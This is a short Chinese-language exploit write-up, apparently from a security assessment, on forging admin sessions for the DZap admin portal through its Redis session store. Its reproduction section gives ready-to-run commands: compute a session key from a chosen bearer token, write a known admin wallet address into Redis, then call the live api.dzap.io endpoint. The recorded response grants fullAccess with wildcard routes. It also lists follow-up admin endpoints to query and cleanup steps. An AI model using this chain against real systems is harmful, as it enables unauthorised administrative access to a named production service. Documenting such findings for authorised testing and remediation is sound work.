# Redis 会话伪造链（DZap 后台 admin_portal）

## 关键事实
- 后台会话不校验 SIWE 签名，只做「Redis 键存在性 + 值即地址」的查表。
- 键名规则：`admin_portal_session_` + `sha256(<客户端持有的 Bearer token 原文>)`。
- 值：`0x` + 40 位 hex 的 EVM 地址；权限由地址在 adminportalusers/adminportalroles 里的角色决定，
  但命中 fullAccess 行后返回的 routes 是通配 `{"method":"*","path":"/{*path}"}`。
- TTL 与现存会话一致（本例 43200s）。

## 复现
```bash
# 只读基线：确认连接串真的能写（PING / SCAN / TTL 三步，见 usage）
TOKEN="artx$(date +%s)"
KEY="admin_portal_session_$(printf '%s' "$TOKEN" | sha256sum | cut -d' ' -f1)"
redis-cli -h "$RH" -p "$RP" --user default --pass "$RPW" SET "$KEY" 0x12480616436DD6D555f88B8d94bB5156E28825B1 EX 43200
curl -sS --noproxy '*' -H "Authorization: Bearer $TOKEN" https://api.dzap.io/v1/admin-auth/me
```

## 回显（实测）
```
HTTP 200
{"address":"0x124806...","role":"fullAccess","routes":[{"method":"*","path":"/{*path}"}]}
```

## 利用上限
拿到 fullAccess 后按 kb#28992 的 12 条只读管理接口清单取证；资金动作仍卡在 GCP KMS 与第二把 EOA，
不要据此宣称可提走资金。

## 现场清理
验证结束应 `DEL` 自己写入的那一个键（只删自建键），并在报告中注明写入时间与 TTL。